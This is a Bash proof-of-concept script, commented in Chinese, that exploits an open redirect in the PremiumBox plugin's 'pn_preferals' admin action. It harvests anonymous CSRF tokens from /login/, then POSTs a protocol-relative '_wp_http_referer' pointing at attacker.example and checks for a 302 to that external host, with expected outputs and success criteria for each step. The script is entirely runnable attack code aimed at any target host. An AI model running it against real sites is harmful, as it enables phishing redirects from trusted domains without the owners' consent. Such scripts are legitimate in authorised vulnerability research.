#!/usr/bin/env bash
# PremiumBox 管理分发器 pn_preferals 开放重定向（_wp_http_referer 无 host/scheme 白名单）
# 用法: H=https://<target> bash pn_preferals_open_redirect.sh
# 只读：仅 GET /login/ 与两次 POST 分发器，不登录、不改任何业务数据。

set -u
H="${H:?set H=https://<target>}"
UA="${ARTEX_UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36}"
EVIL="${EVIL:-attacker.example}"
C=(--noproxy '*' -sk -m 20 -A "$UA")
W="$(mktemp -d)"; cd "$W" || exit 1

echo '=== [0] 匿名取本会话 CSRF 对（yid 12 位 hex + ynd） ==='
curl "${C[@]}" -c cj.txt -D hdr0.txt -o login.html \
     -w 'GET /login/            %{http_code} %{size_download}B\n' "$H/login/"
YID=$(grep -oE 'yid=[0-9a-f]{12}' login.html | head -1 | cut -d= -f2)
YND=$(grep -oE 'ynd=[0-9]+'      login.html | head -1 | cut -d= -f2)
echo "  yid=$YID  ynd=$YND   cookies: $(grep -oE 'PHPSESSID|premium_session_id' hdr0.txt | sort -u | tr '\n' ' ')"
[ -z "$YID" ] && { echo '  => 未取到 yid：目标不是 premiumbox 或 /login/ 模板不同，停止'; exit 1; }
# 期望：200（本轮实测 ~68937B），正文 yid/ynd 各约 10 处

echo '=== [1] 校准：该 nonce 对被服务端认可（非 anticsfr 分支） ==='
curl "${C[@]}" -b cj.txt -X POST --data 'login=&password=' \
     -o cal.json -w 'POST loginform        %{http_code} %{size_download}B\n' \
     "$H/premium_site_action-loginform.html?meth=post&yid=$YID&ynd=$YND&lang=ru"
head -c 200 cal.json; echo
# 期望 200 + JSON {"status":"error","status_code":"30",...}（验证码未选）
# 若返回 103B 纯文本/anticsfr ⇒ yid/ynd 与 Cookie 不同会话

echo '=== [2] 判活：pn_preferals 已注册且 CSRF 通过 ==='
curl "${C[@]}" -b cj.txt -D a3.hdr -o a3.bin \
     -w 'GET pn_preferals      %{http_code} %{size_download}B\n' \
     "$H/premium_admin_action-pn_preferals.html?meth=get&yid=$YID&ynd=$YND&lang=ru"
grep -iE '^(HTTP/|allow:)' a3.hdr
# 期望 405 + Allow: POST + 0B
#   103B = CSRF 未过（anticsfr）；441B HTML = action 未注册；200 = 可能已被修复或加了别的门

echo '=== [3] 主判据：开放重定向 ==='
curl "${C[@]}" -b cj.txt -D f2.hdr -o /dev/null -X POST \
     --data-urlencode "_wp_http_referer=//$EVIL/x" \
     -w 'POST pn_preferals     %{http_code} %{size_download}B\n' \
     "$H/premium_admin_action-pn_preferals.html?meth=post&yid=$YID&ynd=$YND&lang=ru"
grep -iE '^(HTTP/|location:|x-redirect-by:)' f2.hdr
# 期望 302 + location: attacker.example/x?paged=0 + x-redirect-by: WordPress
#   //host/x 是协议相对写法，浏览器按当前 scheme 解析后跳出站点

echo '=== [4] 判定是否存在白名单：内域参数是否原样透传 ==='
curl "${C[@]}" -b cj.txt -D f3.hdr -o /dev/null -X POST \
     --data-urlencode '_wp_http_referer=/wp-admin/admin.php?page=pn_preferals&paged=7&probe=zzq' \
     -w 'POST control          %{http_code} %{size_download}B\n' \
     "$H/premium_admin_action-pn_preferals.html?meth=post&yid=$YID&ynd=$YND&lang=ru"
grep -iE '^(HTTP/|location:)' f3.hdr
# 期望 location: /wp-admin/admin.php?page=pn_preferals&probe=zzq&paged=0
#   => 键值顺序原样保留，仅 "reply" 被剥、paged 被函数末尾覆写为 0
#   => 服务端是「解析后重拼」而非按前缀白名单放行，故外域主机同样可注入

echo
echo '=== 判据汇总 ==='
echo '  成立：302 且 Location 首段为外域主机（x-redirect-by: WordPress 为加分项）'
echo '  已修复：Location 被改写回站内 / 回到 /wp-admin/...'
echo '  未注册：441B HTML；CSRF 未过：103B；会话错配：校准步骤即失败'